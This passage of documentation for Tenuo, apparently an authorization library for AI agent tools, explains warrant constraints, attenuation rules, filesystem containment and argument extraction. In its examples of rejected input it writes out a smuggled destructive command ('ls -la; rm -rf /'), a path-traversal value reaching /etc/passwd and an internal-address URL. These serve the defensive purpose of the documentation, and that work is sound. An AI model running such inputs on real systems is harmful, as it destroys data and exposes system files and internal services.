# Warrant requires ["read", "write"] permissions
warrant = (Warrant.mint_builder()
    .capability("access_resource", permissions=Contains(["read", "write"]))
    .holder(key.public_key)
    .ttl(3600)
    .mint(key)
)

# Matches: ["read", "write", "admin"]
# Doesn't match: ["read"] (missing "write")
```

---

### Subset

List must be a subset of allowed values.

```python
from tenuo import Subset

# List must only contain allowed values
Subset(["staging", "dev", "test"])
```

**Example:**
```python
from tenuo import Warrant, Subset

# Warrant allows only specific environments
warrant = (Warrant.mint_builder()
    .capability("deploy", environments=Subset(["staging", "dev"]))
    .holder(key.public_key)
    .ttl(3600)
    .mint(key)
)

# Matches: ["staging"]
# Matches: ["staging", "dev"]
# Doesn't match: ["staging", "production"] (includes disallowed "production")
```

---

### All (AND)

All nested constraints must match.

```python
from tenuo import All, Pattern, Range

# Path must match pattern AND size must be in range
All([
    Pattern("/data/*"),
    Range.max_value(1000)
])
```

**Use case:** Combine multiple constraint types for the same parameter.

---

### AnyOf (OR)

At least one nested constraint must match.

```python
from tenuo import AnyOf, Pattern

# Path must match at least one pattern
AnyOf([
    Pattern("/data/reports/*"),
    Pattern("/data/analytics/*")
])
```

> [!NOTE]
> **`AnyValue` vs `AnyOf`**: These are different!
> - `AnyOf([...])` - OR composite: at least one constraint must match
> - `AnyValue()` - Alias for `Wildcard()`: allows any value for a specific field in zero-trust mode
>   (`Any` is a deprecated alias and emits `DeprecationWarning`)

> [!NOTE]
> **Attenuation rule: every child branch must be covered by a parent branch.** `AnyOf -> AnyOf` attenuation is valid when the child's set of alternatives is a subset of the parent's: each child branch must be a valid attenuation of at least one parent branch. For example, `AnyOf([Subpath("/var"), Subpath("/srv")]) -> AnyOf([Subpath("/var/log")])` is valid; adding a new branch not in the parent is rejected.

---

### Not

Negation of a constraint.

```python
from tenuo import Not, Exact

# Anything except "production"
Not(Exact("production"))
```

> [!NOTE]
> **Attenuation rule: the inner constraint direction is inverted.** `Not(child_inner)` is a valid attenuation of `Not(parent_inner)` when the **child inner is at least as permissive as the parent inner** (the opposite of the usual direction). Because `Not` flips accepted/rejected sets, a wider inner produces a narrower outer. For example, `Not(Exact("admin")) -> Not(OneOf(["admin","root"]))` is valid (child inner is wider, so the child `Not` accepts fewer values). Attempting to narrow the inner (`Not(OneOf([...])) -> Not(Exact(...))`) is rejected because it widens the outer accepted set.

---

### CEL (Common Expression Language)

Complex logic using CEL expressions for advanced authorization rules.

> [!NOTE]
> **Optional Feature (Rust)**: CEL support requires the `cel` feature flag:
> ```toml
> tenuo = { version = "0.2", features = ["cel"] }
> ```
> This reduces dependencies for users who don't need CEL. Without the feature, CEL
> constraints can still be deserialized (for wire format interoperability), but 
> evaluation returns `FeatureNotEnabled { feature: "cel" }`.
> 
> Python SDK always includes CEL support.

```python
from tenuo import CEL

# Simple comparison
CEL("amount < 10000 && amount > 0")

# Multi-parameter validation
CEL("budget < revenue * 0.1 && currency == 'USD'")
```

**How it works:**
- CEL expressions evaluate to **boolean** (true/false)
- For **object values**, each field becomes a top-level variable. The whole object is available
  through the opt-in `tenuo_object()` function. Use `has(tenuo_object().field)` to test an
  optional field, for example `amount <= 4000 && (!has(tenuo_object().approve) ||
  tenuo_object().approve == false)`. A field named `value` keeps its existing top-level binding,
  and list-oriented `value.all(...)` policies continue to reject objects.
- For **primitive values**, the value is available as `value`
- Expressions are **compiled once** and cached for performance (max 1000 entries)

**Example:**
```python
from tenuo import Warrant, CEL

# Budget must be less than 10% of revenue
warrant = (Warrant.mint_builder()
    .capability("create_campaign", 
        budget_check=CEL("budget < revenue * 0.1 && budget > 0"))
    .holder(key.public_key)
    .ttl(3600)
    .mint(key))

# When tool is called with:
# create_campaign(budget=5000, revenue=100000, ...)
# CEL evaluates: 5000 < 100000 * 0.1 && 5000 > 0 -> true (OK)
```

#### Standard Library Functions

Tenuo provides built-in functions for common use cases:

**Time Functions:**

```python
# Check if timestamp hasn't expired
CEL("!time_is_expired(deadline)")

# Only allow if created within last hour
CEL("time_since(created_at) < 3600")

# Get current time (requires dummy arg due to library limitation)
CEL("time_now(null).startsWith('2024')")
```

| Function | Signature | Description |
|----------|-----------|-------------|
| `time_now(unused)` | `(_) -> String` | Returns current time in RFC3339 format |
| `time_is_expired(ts)` | `(String) -> bool` | Checks if RFC3339 timestamp has passed |
| `time_since(ts)` | `(String) -> i64` | Seconds since RFC3339 timestamp (0 if invalid/future) |

**Network Functions:**

```python
# Only allow requests from internal network
CEL("net_in_cidr(ip, '10.0.0.0/8') || net_in_cidr(ip, '192.168.0.0/16')")

# Block public IPs
CEL("net_is_private(source_ip)")
```

| Function | Signature | Description |
|----------|-----------|-------------|
| `net_in_cidr(ip, cidr)` | `(String, String) -> bool` | Check if IP (v4/v6) is in CIDR block |
| `net_is_private(ip)` | `(String) -> bool` | Check if IP is in private range (RFC 1918) |

**Time-bounded Example:**
```python
from tenuo import Warrant, CEL

# Only allow if order created within last 24 hours
warrant = (Warrant.mint_builder()
    .capability("process_order", 
        freshness=CEL("time_since(created_at) < 86400"))
    .holder(key.public_key)
    .ttl(3600)
    .mint(key))
```

**Network Example:**
```python
from tenuo import Warrant, CEL

# Only allow API calls from private network
warrant = (Warrant.mint_builder()
    .capability("api_call", 
        network=CEL("net_in_cidr(source_ip, '10.0.0.0/8')"))
    .holder(key.public_key)
    .ttl(3600)
    .mint(key))
```

#### CEL Attenuation

Child CEL constraints are automatically combined with parent using AND logic:

```python
from tenuo import Warrant, CEL

# Parent: budget < 10000
parent = (Warrant.mint_builder()
    .capability("spend", budget_rule=CEL("budget < 10000"))
    .holder(key.public_key)
    .ttl(3600)
    .mint(key))

# Child: Add additional constraint (auto-AND'd with parens)
child = (parent.grant_builder()
    .capability("spend", budget_rule=CEL("currency == 'USD'"))
    .grant(key))

# Effective child expression: (budget < 10000) && (currency == 'USD')
```

#### Syntactic Monotonicity (Conservative Approach)

Tenuo enforces **Syntactic Monotonicity** for CEL, not Semantic Monotonicity.

Child expression must **literally** be `(parent) && (new_predicate)`. Both the parent and the additional predicate must be parenthesized. It cannot be a semantically equivalent but differently structured expression.

> [!IMPORTANT]
> The additional predicate **must** be wrapped in parentheses. Without them,
> `(parent) && x || y` is parsed by CEL as `((parent) && x) || y` due to
> operator precedence (`&&` binds tighter than `||`), which is NOT a subset
> of the parent expression.

```python
from tenuo import Warrant, CEL

# Parent CEL
parent = (Warrant.mint_builder()
    .capability("api_call", network=CEL("net_in_cidr(ip, '10.0.0.0/8')"))
    .holder(key.public_key)
    .ttl(3600)
    .mint(key))

# REJECTED: Semantically narrower but not syntactically derived
child = (parent.grant_builder()
    .capability("api_call", network=CEL("net_in_cidr(ip, '10.1.0.0/16')"))  # FAILS
    .grant(key))
# Even though 10.1.0.0/16 is subset of 10.0.0.0/8, this is REJECTED

# ALLOWED: Syntactically derived with parenthesized predicate
child = (parent.grant_builder()
    .capability("api_call", 
        network=CEL("(net_in_cidr(ip, '10.0.0.0/8')) && (net_in_cidr(ip, '10.1.0.0/16'))"))
    .grant(key))
# Now it's ALLOWED because it's (parent) && (additional_check)

# REJECTED: Unparenthesized remainder (precedence bypass)
child = (parent.grant_builder()
    .capability("api_call",
        network=CEL("(net_in_cidr(ip, '10.0.0.0/8')) && true || false"))
    .grant(key))
# REJECTED: "true || false" is not parenthesized
```

#### Why Syntactic?

Semantic analysis (proving one expression is strictly narrower) requires:
- Automated theorem proving
- Understanding domain semantics (CIDR blocks, time logic, etc.)
- Potential false negatives or security holes

Syntactic monotonicity is **conservative but secure**: If the child is `(parent) && (X)`, the parenthesized conjunction is guaranteed to be narrower or equal regardless of what `X` evaluates to.

**Recommendation**: Use simpler constraint types (Pattern, Range, OneOf) when possible. Reserve CEL for truly complex logic that can't be expressed otherwise.

#### Security Properties

**Sandboxed Execution**: CEL cannot execute arbitrary code, only evaluate expressions  
**Deterministic**: Same inputs always produce same results  
**Cached Programs**: Compiled expressions cached (max 1000) for performance  
**Type Safe**: Must return boolean or evaluation fails  
**No Side Effects**: Expressions are pure - no I/O, no state mutation  
**Safe Standard Library**: Only time/network parsing functions, no file/network I/O

#### Security Considerations

##### DoS Protection

While CEL expressions are sandboxed, extremely complex expressions could still consume CPU:

```python
# Potentially expensive (though bounded by compilation)
CEL("(((((a && b) || (c && d)) && ((e || f) && (g || h))) || ...) ...")
```

**Mitigations in place:**
- **Compilation fails** on malformed expressions (syntax errors caught early)
- **Cache limit** (1000 entries) prevents unbounded memory growth
- `cel-interpreter` v0.8.1 (no known DoS vulnerabilities)

##### Best Practices
- **Keep expressions simple** - prefer built-in constraint types when possible
- **Test expressions** before deployment with representative inputs
- **Use syntactic attenuation** - child must be `(parent) && (X)` for safety

##### Important Notes
- CEL expressions **must return boolean**. Non-boolean results cause `CelError`.
- The constraint key (e.g., `"budget_check"`) is informational; the expression defines the logic.
- **Syntactic monotonicity** is enforced for attenuation (see above).
- Standard library functions are safe and deterministic (no I/O beyond time/IP parsing).

---

## Constraint Narrowing (Attenuation)

When attenuating a warrant, child constraints must be **contained** within parent constraints.

### Attenuation Compatibility Matrix

| Parent Type | Can Attenuate To |
|-------------|------------------|
| `Wildcard()` | **Any** constraint type (universal) |
| `Pattern()` | Pattern (if narrower), Exact (if matches) |
| `Regex()` | **Same** Regex only, Exact (if matches) |
| `Exact()` | Same Exact only |
| `OneOf()` | OneOf (subset), Exact (if in set) |
| `NotOneOf()` | NotOneOf (more exclusions) |
| `Range()` | Range (narrower bounds), Exact (if in range) |
| `Cidr()` | Cidr (subnet), Exact (if IP in network) |
| `UrlPattern()` | UrlPattern (narrower), Exact (if matches) |
| `Contains()` | Contains (more required values) |
| `Subset()` | Subset (fewer allowed values) |
| `All()` | All (more constraints) |
| `AnyOf()` | AnyOf (child branches ⊆ parent branches) |
| `Not()` | Not (child inner must be >= as permissive as parent inner; direction inverted) |
| `CEL()` | CEL (parenthesized conjunction with parent) |
| `Subpath()` | Subpath (narrower root), Exact (if path contained) |
| `UrlSafe()` | UrlSafe (more restrictive), Exact (if URL is safe) |
| `Shlex()` | Shlex (fewer allowed binaries), Exact (if command matches) |

**Key Limitations**:
- **Regex**: Cannot narrow to different regex patterns (undecidable subset problem)
- **Exact**: Cannot change value at all
- **Range**: If parent bound is exclusive, child cannot make it inclusive at the same value (would widen)
- **No attenuation TO Wildcard** (from non-Wildcard parents): Would re-widen authority
- **Not**: Attenuation direction is inverted. `Not(parent_inner) -> Not(child_inner)` is valid only when the child inner is **at least as permissive** as the parent inner (i.e. `child_inner.validate_attenuation(parent_inner)` succeeds). Narrowing the inner widens the outer accepted set, which is rejected.
- **AnyOf (OR)**: Every child branch must be covered by at least one parent branch. Adding a new branch not present in the parent is rejected as privilege escalation.
- **CEL**: Child must be `(parent) && (extra)`. The extra predicate must be parenthesized to prevent `||` precedence bypass.

### Cross-Type Containment

Some constraint types can contain different types during attenuation:

| Parent | Child | Containment Rule |
|--------|-------|------------------|
| `Wildcard()` | Any type | Universal parent - contains everything |
| `Pattern("*@co.com")` | `Exact("cfo@co.com")` | Child matches parent glob |
| `Regex(r"^dev-.*")` | `Exact("dev-web")` | Child matches parent regex |
| `Range(min=0, max=100)` | `Exact(50)` | Child numeric value within range |
| `Cidr("10.0.0.0/8")` | `Exact("10.1.2.3")` | Child IP within parent network |
| `Cidr("10.0.0.0/8")` | `Cidr("10.1.0.0/16")` | Child is subnet of parent |
| `UrlPattern("https://*.example.com/*")` | `Exact("https://api.example.com/v1")` | Child URL matches parent pattern |
| `UrlPattern("https://*.example.com/*")` | `UrlPattern("https://api.example.com/v1/*")` | Child pattern is narrower |
| `OneOf(["a","b","c"])` | `Exact("b")` | Child value is in parent set |
| `OneOf(["a","b","c"])` | `OneOf(["a","b"])` | Subset of parent set |
| `Subpath("/data")` | `Exact("/data/file.txt")` | Child path within parent root |
| `UrlSafe()` | `Exact("https://api.example.com/v1")` | Child URL passes safety check |
| `Shlex(allow=["ls"])` | `Exact("ls -la")` | Child command passes shlex check |

#### Special Rules

| Rule | Description |
|------|-------------|
| `Wildcard` parent | Contains ANY child constraint type |
| `Wildcard` child | NEVER allowed (would widen permissions) |
| `Regex` -> `Regex` | Must be IDENTICAL pattern (subset undecidable) |
| `Range` inclusivity | Exclusive bounds cannot become inclusive at same value |

---

## Limits

To ensure system stability and prevent denial-of-service attacks, the following hard limits are enforced:

- **Max Constraint Depth**: **32 levels** (e.g. `Not(Not(...))` nested 32 times).
- **Max Constraint Size**: Generally bounded by the 64KB Max Warrant Size.

For most use cases, depth 32 is more than sufficient. Generated policies from automated systems should respect this limit.

---

### Attenuation Examples

```python
# Wildcard -> Anything: Wildcard is the universal parent
parent = Wildcard()
child = Pattern("staging-*")  # OK - Wildcard contains everything
child = Range(min=0, max=100)         # OK - even different types
child = Wildcard()            # OK - Wildcard contains Wildcard

# Nothing -> Wildcard: would expand permissions
parent = Pattern("*")
child = Wildcard()  # FAILS - cannot widen to Wildcard

# Pattern -> Exact: exact value must match the pattern
parent = Pattern("*@company.com")
child = Exact("cfo@company.com")  # OK - matches pattern

# Regex -> Exact: exact value must match the regex
parent = Regex(r"^dev-.*$")
child = Exact("dev-web")  # OK - matches regex
child = Exact("production")   # FAILS - doesn't match

# Regex -> Regex: must be identical (subset is undecidable)
parent = Regex(r"^staging-.*$")
child = Regex(r"^staging-.*$")      # OK - identical
child = Regex(r"^staging-web$")     # FAILS - even if semantically narrower

# Range -> Exact: numeric value must be within range
parent = Range(min=0, max=100)
child = Exact(50)     # OK - 50 is in [0, 100]
child = Exact(150)    # FAILS - 150 > 100
child = Exact("50")   # FAILS - a string is not a number

# OneOf -> Exact: exact value must be in the set
parent = OneOf(["read", "write", "delete"])
child = Exact("read")  # OK - "read" is in set

# OneOf -> OneOf (subset): remove values you don't need
parent = OneOf(["staging", "production", "dev"])
child = OneOf(["staging", "dev"])  # OK - subset of parent

# NotOneOf -> NotOneOf: must exclude MORE values
parent = NotOneOf(["admin"])
child = NotOneOf(["admin", "root"])  # OK - excludes more

# Contains -> Contains: must require MORE values
parent = Contains(["read"])
child = Contains(["read", "write"])  # OK - requires more

# Subset -> Subset: must allow FEWER values
parent = Subset(["a", "b", "c"])
child = Subset(["a", "b"])  # OK - allows fewer
```

### Incompatible Cross-Types

- `Pattern` -> `Range`: String matching vs numeric bounds
- `OneOf` -> `Pattern`: Set membership vs glob matching
- `OneOf` -> `NotOneOf`: `NotOneOf` accepts values outside the parent's allowlist (privilege escalation). Use `OneOf(subset)` instead.
- Non-Wildcard -> `Wildcard`: Would expand permissions

### Pattern Narrowing

```python
from tenuo import Warrant, Pattern

# Parent: /data/*
parent = (Warrant.mint_builder()
    .capability("read_file", path=Pattern("/data/*"))
    .holder(key.public_key)
    .ttl(3600)
    .mint(key))

# Child: /data/reports/* (narrower) - OK
child = (parent.grant_builder()
    .capability("read_file", path=Pattern("/data/reports/*"))
    .grant(key))

# Child: /* (wider) - FAILS
child = (parent.grant_builder()
    .capability("read_file", path=Pattern("/*"))
    .grant(key))  # MonotonicityViolation
```

### Range Narrowing

```python
from tenuo import Warrant, Range

# Parent: max 15 replicas
parent = (Warrant.mint_builder()
    .capability("scale", replicas=Range.max_value(15))
    .holder(key.public_key)
    .ttl(3600)
    .mint(key))

# Child: max 10 (narrower) - OK
child = (parent.grant_builder()
    .capability("scale", replicas=Range.max_value(10))
    .grant(key))

# Child: max 20 (wider) - FAILS
child = (parent.grant_builder()
    .capability("scale", replicas=Range.max_value(20))
    .grant(key))  # MonotonicityViolation
```

### OneOf Narrowing

```python
from tenuo import Warrant, OneOf

# Parent: ["a", "b", "c"]
parent = (Warrant.mint_builder()
    .capability("action", type=OneOf(["a", "b", "c"]))
    .holder(key.public_key)
    .ttl(3600)
    .mint(key))

# Child: ["a", "b"] (subset) - OK
child = (parent.grant_builder()
    .capability("action", type=OneOf(["a", "b"]))
    .grant(key))

# Child: ["a", "b", "d"] (adds "d") - FAILS
child = (parent.grant_builder()
    .capability("action", type=OneOf(["a", "b", "d"]))
    .grant(key))  # MonotonicityViolation
```

### Regex Narrowing

**Regex constraints are conservative**: Child regex must have **identical pattern** to parent.

```python
from tenuo import Warrant, Regex, Exact

# Parent: regex pattern
parent = (Warrant.mint_builder()
    .capability("query", env=Regex(r"^(staging|dev)-.*$"))
    .holder(key.public_key)
    .ttl(3600)
    .mint(key))

# Cannot narrow to different regex (even if provably narrower) - FAILS
child = (parent.grant_builder()
    .capability("query", env=Regex(r"^staging-.*$"))
    .grant(key))  # MonotonicityViolation

# Can keep same pattern - OK
child = (parent.grant_builder()
    .capability("query", env=Regex(r"^(staging|dev)-.*$"))
    .grant(key))

# Can narrow to Exact (if it matches parent regex) - OK
child = (parent.grant_builder()
    .capability("query", env=Exact("staging-web"))
    .grant(key))
```

**Why**: Determining if one regex is a subset of another is undecidable in general. Tenuo takes a conservative approach for security.

**Recommendation**: Use `Pattern()` for simple matching that needs attenuation, or `Exact()` for specific values.

---

## Using Constraints with Tools

### With @guard Decorator

```python
from tenuo import guard, Pattern, Range

@guard(tool="transfer_money")
def transfer_money(account: str, amount: float):
    # Tenuo checks: 
    # - "account" against any Pattern/Exact constraint
    # - "amount" against any Range constraint
    ...
```

### With guard()

```python
from tenuo.langchain import guard

# Protect tools with bound warrant
protected = guard([read_file, write_file, delete_file], bound)
```

---

## Common Patterns

### Wildcard to Specific Constraints

```python
# Parent: any query
async with mint(Capability("search", query=Wildcard())):
    # Child: narrow to pattern
    async with grant(Capability("search", query=Pattern("*public*"))):
        await search(query="public data")  # OK
```

### File Path Constraints

```python
# Read-only access to reports directory
async with mint(Capability("read_file", path=Subpath("/data/reports"))):
    await read_file(path="/data/reports/q3.csv")  # OK
    await read_file(path="/etc/passwd")           # FAILS
```

### Replica/Capacity Limits

```python
# Limit replica counts
async with mint(Capability("scale", replicas=Range.max_value(15))):
    await scale(replicas=5)   # OK
    await scale(replicas=20)  # FAILS
```

### Environment Restrictions

```python
# Only staging and dev
async with mint(Capability("deploy", env=OneOf(["staging", "dev"]))):
    await deploy(env="staging")    # OK
    await deploy(env="production") # FAILS
```

### Scoped Database Access

```python
# Only specific tables
async with mint(Capability("query", table=OneOf(["users", "orders"]))):
    await query(table="users")   # OK
    await query(table="secrets") # FAILS
```

---

## Pattern Best Practices

### Pattern Uses Glob Syntax, Not Regex

`Pattern` uses **glob syntax** (like shell wildcards), not regular expressions:

| Syntax | Meaning | Example |
|--------|---------|---------|
| `*` | Match any characters | `staging-*` --> `staging-web` |
| `?` | Match single character | `env-?` --> `env-a` |
| `[abc]` | Character class | `[abc].txt` --> `a.txt` |
| `[!abc]` | Negated character class | `[!0-9]*` --> non-numeric start |

> [!WARNING]
> **Not supported:** `{a,b}` brace alternation is **not** supported. Curly braces are treated as literal characters. Use `AnyOf` for alternation.

**Common mistakes:**
```python
# WRONG: Pipe is not OR in glob
Pattern("weather *|news *")  # Treats | as literal character

# WRONG: Braces are not alternation in Tenuo patterns
Pattern("{dev,staging}-*")  # Matches literal "{dev,staging}-web", not "dev-web"

# CORRECT: Use AnyOf() for alternation
AnyOf([Pattern("dev-*"), Pattern("staging-*")])

# CORRECT: Or use OneOf for known values
OneOf(["dev-web", "staging-web"])
```

### Prefer Explicit Over Permissive

```python
# Too permissive - matches everything
Pattern("*")

# Better - explicit prefix
Pattern("staging-*")

# Best for known values - use Exact or OneOf
Exact("staging-web")
OneOf(["staging-web", "staging-db"])
```

### Keep Patterns Simple

Attenuation validation works best with simple prefix/suffix patterns:

```python
# Simple prefix - attenuation works reliably
Pattern("/data/*")           # Parent
Pattern("/data/reports/*")   # Child (narrower)

# Complex patterns - attenuation requires exact equality
Pattern("pre-*-suf")  # Middle wildcard, conservative validation
```

### Use Exact/OneOf for High-Security Cases

When precision matters more than flexibility:

```python
# For known, enumerable values
OneOf(["read", "write", "delete"])

# For exact matches
Exact("/etc/passwd")  # Only this exact path

# For IP ranges
Cidr("10.0.0.0/8")
```

---

## Defense in Depth: File Paths

`Subpath` answers a logical question: is this path inside the root the warrant delegated? It normalizes `.` and `..` and does not look at the filesystem, because the warrant may be checked on a different machine from the one that opens the file.

Opening the file is the executor's step. The Rust SDK `filesystem` feature does both in the guarded call: it verifies the warrant, requires the leaf `Subpath` to sit inside a logical ceiling the executor configured, maps that logical path under a pinned local directory, and opens it through [`path_jail`](https://github.com/tenuo-ai/path_jail). The tool body receives a file, not a path to open later.

```rust
use std::io::Read;
use tenuo::sdk::prelude::*;

const READ_FILE: &str = "read_file";
const PATH: &str = "path";

// Warrants name /workspace; this executor maps it to its job directory.
let workspace = Workspace::new(
    "/workspace",
    "/srv/jobs/job-1842",
    Containment::Atomic,
)?
    .limit_capability(READ_FILE, CapabilityAccess::read_only());
let session = runtime
    .session_from_warrant(warrant)?
    .with_filesystem(workspace);

let body = session.guard(&call, |authorized| {
    let mut file = authorized.open(PATH, OpenOptions::read_only())?;
    let mut body = String::new();
    file.read_to_string(&mut body)?;
    Ok::<_, std::io::Error>(body)
})?;
let body = body.into_inner();
```

The filesystem types are available from `tenuo::sdk::prelude::*`. `FilesystemError` converts into `std::io::Error` and keeps `NotFound` and `PermissionDenied`. `open` takes the argument name, not another path. The path is the one the warrant already allowed, and it must already be normalized: `//`, `.`, `..`, `\`, and a trailing slash are refused, because `Pattern` and `NotOneOf` saw the raw string.

Every capability needs an explicit `limit_capability` entry by default. This makes a misspelled or forgotten capability fail closed with `CapabilityLimitMissing`, and stops a `read_file` handler from accidentally requesting `write_truncate`. Use the narrow presets `read_only`, `write_existing`, `append_existing`, and `create_new`; reserve `full_access` for handlers that genuinely need every mode. `allow_handler_selected_access` is an explicit escape hatch for dynamic capability sets. Capability and argument names match the dynamic tool schema, so define shared constants when they are reused.

Creating a file requires Linux x86_64 or aarch64. `Atomic` is that kernel open. On macOS, BSD, and other architectures, `Atomic` cannot be constructed and `BestEffort` refuses `create` and `create_new`, because a parent directory swapped for a symlink can leave the new file outside the jail. The workaround is to create the file in the executor and open it with `write_truncate`. `BestEffort` uses `O_NOFOLLOW` on the final component and reports that on the opened file. Linux x86_64 and aarch64 do not fall back: if `openat2` is missing or blocked, `Workspace::new` fails. Truncate runs only after the opened handle is checked. Symlinks are rejected. On the kernel path the relative path, including a narrowed leaf such as `reports/q4.md`, is what `openat2` opens. Every platform also verifies that the opened descriptor resolves to that exact relative spelling. That check compares the jail root's path, not its inode, and the error does not include the host directory. Linux performs the check through `/proc/self/fd`; macOS uses `F_GETPATH`. `Workspace::new` probes that facility so a broken deployment fails at startup with `EntryCheckUnavailable`, rather than on its first request.

| Host | Containment to choose | Create files | Descriptor-path requirement | CI status |
|------|-----------------------|--------------|-----------------------------|-----------|
| Linux x86_64 / aarch64 | `Atomic` for production | Yes | readable `/proc/self/fd` | tested |
| macOS arm64 | `BestEffort` | No | `F_GETPATH` | tested |
| BSD and other Unix | `BestEffort` | No | readable `/dev/fd` | not currently tested |
| Windows | unavailable | No | — | unsupported |

Before deployment, construct the workspace during startup, use `Atomic` on supported Linux hosts, configure every filesystem capability with its narrowest access preset, and run one guarded open against the mounted production volume. The constructor checks the kernel jail and descriptor-path prerequisites; the guarded open additionally checks the actual filesystem and mount behavior.

`OpenedFile` implements the blocking `std::io::{Read, Write, Seek}` traits. In an async service, keep guarded file work short or move the guarded operation and file I/O into the runtime's blocking pool (for example, `tokio::task::spawn_blocking`). Do not turn the descriptor back into a path for a later async open; that discards the guarantee this API provides.

Every `Subpath` branch that covers the argument must sit inside the executor ceiling. `Any` of a wide root and a narrow root is denied when the wide root is outside the ceiling, same as a warrant that is only the wide root.

The open rejects a directory or FIFO that yields a handle, and it rejects a file with an extra hard link, unless the caller turns those checks off. Turning both off leaves the open blocking, so a FIFO can hang the handler. A socket fails before a handle exists. On a case-insensitive directory (ext4 casefold, vfat, SMB), the exact-spelling check rejects a differently cased entry before returning or truncating the handle.

| Layer | What it decides |
|-------|-----------------|
| **Subpath** | The logical path is inside the delegated root, including after `.` and `..` normalization |
| **Open spelling** | The argument is already that normalized form. A different spelling is refused |
| **Workspace ceiling** | Every covering `Subpath` root is inside the directory this executor is willing to expose |
| **Opened handle** | The directory entry that was opened is the named path, under the leaf and under the pinned directory |

Enable it with the `filesystem` feature. It is not part of the default build, and `Subpath` itself never consults the disk.

### Python

Python callers do not get a file descriptor from this feature. A tool can still check the path with [`path_jail`](https://github.com/tenuo-ai/path_jail) and then read it. Those are two steps on Linux, macOS, and BSD: a symlink can change between `Jail.join` and the read. `Jail.join` is not the Rust `atomic` open.

```python
from path_jail import Jail  # uv pip install path_jail

jail = Jail("/data")

@guard(tool="read_file")
async def read_file(path: str) -> str:
    # Checked path, then a separate read. Not kernel-enforced.
    return jail.join(path).read_text()
```

---

## Developer Tools

### Debugging with `explain_constraint()`

When debugging why a value was allowed or denied, use `explain_constraint()` for detailed analysis:

```python
from tenuo import Subpath, UrlSafe, Shlex
from tenuo.explain_constraint import explain_constraint

# Detailed path analysis
jail = Subpath("/data")
result = explain_constraint(jail, "/data/../etc/passwd")

print(result)
# PathAnalysis(
#   input='/data/../etc/passwd',
#   normalized='/etc/passwd',
#   root='/data',
#   contained=False,
#   reason='Normalized path escapes root: /etc/passwd is not under /data'
# )

# URL analysis
url_constraint = UrlSafe(allow_domains=["api.example.com"])
result = explain_constraint(url_constraint, "http://127.0.0.1/admin")
# UrlAnalysis(is_safe=False, reason="Host '127.0.0.1' resolves to a private IP address.")

# Shell command analysis  
cmd_constraint = Shlex(allow=["ls", "cat"])
result = explain_constraint(cmd_constraint, "ls -la; rm -rf /")
# CommandAnalysis(safe=False, dangerous_tokens=[';'], reason="Contains dangerous shell operator tokens")
```

### One-Line Protection with `auto_guard()`

For quick prototyping, `auto_guard()` applies sensible defaults based on parameter names:

```python
from tenuo import auto_guard
from openai import OpenAI

# Automatically applies:
# - Subpath("/data") to params named "path", "file", "directory"
# - UrlSafe() to params named "url", "endpoint"
# - Shlex([]) to params named "command", "cmd"
client = auto_guard(OpenAI())

# With customization
client = auto_guard(
    OpenAI(),
    root="/app/uploads",                    # Custom root for Subpath
    allowed_domains=["api.github.com"],     # Custom domains for UrlSafe
    allowed_bins=["ls", "cat", "grep"],     # Custom bins for Shlex
)
```

> **Note**: `auto_guard()` is for prototyping. In production, use explicit `GuardBuilder` configuration.

---

## Argument Extraction

Tenuo enforces constraints by comparing tool arguments against warrant constraints. The extraction mechanism varies by integration but follows the same principles:

1. **Extract all arguments** - no argument should be hidden from authorization
2. **Include defaults** - default values must be checked (cannot bypass via omission)
3. **Fail securely** - if extraction fails, authorization is denied
4. **Type safety** - arguments converted to appropriate types for constraint checking

### Python SDK (`@guard`)

The `@guard` decorator extracts arguments automatically using Python's `inspect.signature()` API.

**Automatic extraction (default):**

```python
@guard(tool="read_file")
def read_file(path: str, max_size: int = 1000):
    with open(path) as f:
        return f.read()[:max_size]

read_file("/data/file.txt")        # args: {path: "/data/file.txt", max_size: 1000}
read_file("/data/file.txt", 500)   # args: {path: "/data/file.txt", max_size: 500}
```

Default values are always included. This prevents bypasses via omission.

**Manual extraction (`extract_args`):**

```python
@guard(
    tool="transfer",
    extract_args=lambda from_account, to_account, amount, **kw: {
        "source": from_account,
        "destination": to_account,
        "amount": amount
    }
)
def transfer(from_account: str, to_account: str, amount: float, memo: str = ""):
    ...
```

If `extract_args` is provided, Tenuo trusts it completely. Ensure it extracts all security-relevant arguments.

**Parameter renaming (`mapping`):**

```python
@guard(
    tool="transfer",
    mapping={"from_account": "source", "to_account": "destination"}
)
def transfer(from_account: str, to_account: str, amount: float):
    ...
# Extracted as: {source: "...", destination: "...", amount: ...}
```

### Gateway and MCP Extraction

> **Crucial Distinction**: YAML configuration (for Gateway and MCP) is for **argument extraction**, not **authorization policy**.
>
> - **Extraction (YAML)**: Tells Tenuo *where* to find the "path" or "amount" in a request (e.g., "look in the JSON body at key `maxSize`").
> - **Policy (Warrants)**: Tells Tenuo *what* values are allowed (e.g., "max_size must be less than 1000").

The `tenuo-authorizer` extracts constraints from HTTP requests using YAML configuration:

```yaml
tools:
  scale_cluster:
    constraints:
      cluster:
        from: path           # From URL path params
        path: "cluster"

      replicas:
        from: body           # From JSON body
        path: "spec.replicas"
        type: integer

      dry_run:
        from: query          # From query string
        path: "dry_run"
        type: boolean

      tenant_id:
        from: header         # From HTTP header
        path: "X-Tenant-Id"

      environment:
        from: literal        # Static value
        path: ""
        default: "production"

routes:
  - pattern: "/api/v1/clusters/{cluster}/scale"
    method: ["POST"]
    tool: "scale_cluster"
```

**Extraction sources:**

| Source | Description | Example |
|--------|-------------|---------|
| `path` | URL path parameter from route pattern | `/{cluster}/scale` --> `cluster` |
| `query` | Query string parameter | `?dry_run=true` --> `dry_run` |
| `header` | HTTP header value | `X-API-Key: abc123` |
| `body` | JSON body field (dot notation) | `{"spec": {"replicas": 5}}` --> `spec.replicas` |
| `literal` | Static value | Always returns configured value |

**Type conversion:**

| Type | Description | Example |
|------|-------------|---------|
| `string` | Default, no conversion | `"hello"` |
| `integer` | Parse as integer | `"42"` --> `42` |
| `float` | Parse as float | `"3.14"` --> `3.14` |
| `boolean` | Parse as boolean | `"true"` --> `true` |

Body extraction uses dot notation for nested fields: `spec.replicas` matches `{"spec": {"replicas": 5}}`.

### Extraction Security

**Default values must be checked:**

```python
# Vulnerable: extract_args omits max_size
@guard(tool="read_file", extract_args=lambda path, **kw: {"path": path})
def read_file(path: str, max_size: int = 999999): ...

# Secure: automatic extraction includes defaults
@guard(tool="read_file")
def read_file(path: str, max_size: int = 1000): ...
```

**All security-relevant parameters must be extractable:**

```python
# Vulnerable: table not extracted, attacker can query any table
@guard(tool="query", extract_args=lambda query, **kw: {"query": query})
def query_db(query: str, table: str = "users"): ...

# Secure: automatic extraction includes both
@guard(tool="query")
